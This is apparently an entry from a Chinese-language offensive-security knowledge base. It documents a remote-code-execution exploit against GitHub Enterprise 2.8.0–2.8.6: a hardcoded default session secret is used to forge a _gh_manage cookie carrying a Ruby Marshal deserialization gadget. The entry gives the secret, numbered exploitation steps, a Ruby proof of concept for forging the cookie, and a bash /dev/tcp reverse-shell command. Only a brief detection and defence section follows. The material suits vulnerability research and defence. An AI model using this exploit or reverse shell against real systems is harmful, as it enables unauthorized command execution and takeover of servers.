---
id: web-generic-rce-ghes-rack-session-cookie-default-secret-marshal-deserialization
title: GitHub Enterprise 2.8.0–2.8.6 Rack::Session::Cookie 默认 secret 伪造 _gh_manage 会话 cookie：Marshal 反序列化 gadget 触发 RCE
type: scenario
domain: web
path: web/generic
technique: ghes-rack-session-cookie-default-secret-marshal-deserialization
tags:
- web
- ruby
- rails
- github-enterprise
- rack
- session-cookie
- deserialization
- marshal
- hmac
- cookie-forgery
- rce
affected_versions: GitHub Enterprise 2.8.0 - 2.8.6
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-17'
updated: '2026-12-17'
verification:
  verified_by: V1360
  verified_at: '2026-12-17T12:46:12+08:00'
  notes: '已对照原文全文与 2 张图核对：config.ru 62-67 行 Rack::Session::Cookie key=_gh_manage/secret 默认 641dd6454584ddabfed6342cc66281fb、pack(m)+HMAC-SHA1 签名与原文及截图(图1 exploit 横幅 Vulnerable: 2.8.0 - 2.8.6，uid=605(enterprise-manage)；图2 2.8.6 利用)一致；affected_versions 保留 GitHub Enterprise 2.8.0 - 2.8.6（原文正文写 2.8.0 < 2.8.6 且 exploit 横幅明确 2.8.0 - 2.8.6）；--force 理由成立（与 CVE-2024-0200 卡为不同版本、不同 cookie/secret 来源、不同 gadget）；已删除卡内研究者姓名；无 URL/来源。'
url: /docs/web/generic/web-generic-rce-ghes-rack-session-cookie-default-secret-marshal-deserialization/
draft: false
kb_aliases:
- GHES Rack::Session::Cookie 反序列化
- _gh_manage cookie 伪造
- ENTERPRISE_SESSION_SECRET 默认密钥
- GitHub Enterprise 2.8 marshal cookie RCE
- Rack session cookie HMAC 伪造
---

## 一句话结论

GitHub Enterprise 2.8.0–2.8.6 的 manage 端 `config.ru` 使用 `Rack::Session::Cookie`，其 `:secret` 为 `ENV["ENTERPRISE_SESSION_SECRET"] || "641dd6454584ddabfed6342cc66281fb"`（环境变量未设置时回落到硬编码默认值），且会话 cookie `_gh_manage` 内容就是 Marshal 对象；用该默认 secret 对含 Marshal gadget（DeprecatedInstanceVariableProxy → ERB @src eval）的会话重新计算 HMAC-SHA1 并伪造 `_gh_manage` cookie，请求即触发反序列化 RCE。

## 原理

- **源码配置**：GHE manage 端 `/data/enterprise-manage/current/config.ru` 第 62–67 行：
  ```ruby
  use Rack::Session::Cookie,
    :key => "_gh_manage",
    :path => "/",
    :expire_after => 1800,
    :secret => ENV["ENTERPRISE_SESSION_SECRET"] || "641dd6454584ddabfed6342cc66281fb"
  ```
- **Rack::Session::Cookie 结构**：cookie 值为 `<base64(Marshal.dump(session))>--<HMAC-SHA1(secret, base64数据) 的十六进制>`。服务端先验 HMAC，通过后 `Marshal.load(Base64.decode64(...))`——会话内容为任意 Marshal 对象。
- **为什么可伪造**：未配置 `ENTERPRISE_SESSION_SECRET` 时 secret 为硬编码默认值，攻击者可为任意会话内容算出合法 HMAC，签名保护形同虚设；且 session 是 Marshal 对象，可直接塞入恶意对象。
- **构造**：先用 Marshal gadget 生成攻击对象 proxy（`ActiveSupport::Deprecation::DeprecatedInstanceVariableProxy`，`@instance`=ERB 对象且 `@src` 为 `%x(命令)`，`@method`=:result）；`session = {"session_id" => "", "exploit" => proxy}`；`dump = [Marshal.dump(session)].pack("m")`（base64）；`hmac = OpenSSL::HMAC.hexdigest(OpenSSL::Digest::SHA1.new, SECRET, dump)`；`Cookie: _gh_manage=#{CGI.escape("#{dump}--#{hmac}")}`。
- **触发**：服务端反序列化 session 后访问该对象时，DeprecationProxy 的 `method_missing → target → @instance.__send__(@method)` 调用 `ERB#result` → `eval(@src)` 执行命令。原文利用里 `%x(id > /tmp/owned)` 以 `uid=605(enterprise-manage)` 身份写出 `/tmp/owned`。
- 原文同时提到：后续版本（2.8.6）另有一条四链漏洞——外部 SSRF → 内部 Graphite 服务 SSRF → Python `httplib.HTTPConnection` 的 CRLF 注入 → Memcache 中 Ruby 对象被不安全反序列化（原文仅一句带过）。

## 触发条件

- 目标为 GitHub Enterprise 2.8.0–2.8.6（原文标记的受影响区间）；
- 目标 `ENTERPRISE_SESSION_SECRET` 未设置（使用默认 secret）或已知 secret；
- 能向 manage 端发送带伪造 `_gh_manage` cookie 的请求。

## 利用步骤

1. 确认 GHE 版本在 2.8.0–2.8.6。
2. 准备 secret：默认 `641dd6454584ddabfed6342cc66281fb`（或泄露的 `ENTERPRISE_SESSION_SECRET`）。
3. 按 Ruby Marshal gadget 卡生成 proxy（ERB `@src` 写成 `%x(id > /tmp/owned)` / `%x(bash -i >& /dev/tcp/<ip>/<port> 0>&1)`）。
4. `session = {"session_id" => "", "exploit" => proxy}`；`dump = [Marshal.dump(session)].pack("m")`；`hmac = OpenSSL::HMAC.hexdigest(OpenSSL::Digest::SHA1.new, SECRET, dump)`。
5. 发请求，Cookie: `_gh_manage=#{CGI.escape("#{dump}--#{hmac}")}`。
6. 验证：看 `/tmp/owned` 内容（`ls -l /tmp/owned; cat /tmp/owned`），或等反弹 shell。

## PoC

```ruby
require 'erb'; require 'base64'; require 'openssl'; require 'cgi'
SECRET = "641dd6454584ddabfed6342cc66281fb"   # 默认 ENTERPRISE_SESSION_SECRET
# proxy: 见 Ruby Marshal gadget 卡（ERB @src + DeprecatedInstanceVariableProxy）
session = {"session_id" => "", "exploit" => proxy}
dump = [Marshal.dump(session)].pack("m")
hmac = OpenSSL::HMAC.hexdigest(OpenSSL::Digest::SHA1.new, SECRET, dump)
cookie = "_gh_manage=#{CGI.escape("#{dump}--#{hmac}")}"
# 作为 Cookie 头发送；/tmp/owned 生成即为成功
```

## 变体与关联

- 通用 gadget 细节见 `web-generic-ruby-marshal-deprecatedinstancevariableproxy-erb-erubis-eval-rce`。
- 同产品后续的“Marshal cookie + HMAC 签名”模式：`web-generic-rce-ghes-cve-2024-0200-unsafe-reflection-marshal-cookie-rce`（`_gh_render` cookie，先用不安全反射泄 `ENTERPRISE_SESSION_SECRET`）。
- Rails 另一 Marshal 入口：`web-generic-rce-rails-activestorage-cve-2019-5420-marshal-messageverifier-deserialization`。
- 原文提到的 2.8.6 后续链（SSRF→Graphite→httplib CRLF→Memcache 反序列化）仅一句提及，未展开。

## 检测与防御

- 检测：`_gh_manage` cookie HMAC 校验失败/解析异常；Ruby 进程 `Marshal.load` 报错；manage 端出现异常命令执行（/tmp 新文件、外连）。
- 防御：升级 GHE 到修复版本；务必设置随机的 `ENTERPRISE_SESSION_SECRET`；不要把会话存储为 Marshal 对象（用 JSON）；manage 端最小权限、网络隔离。
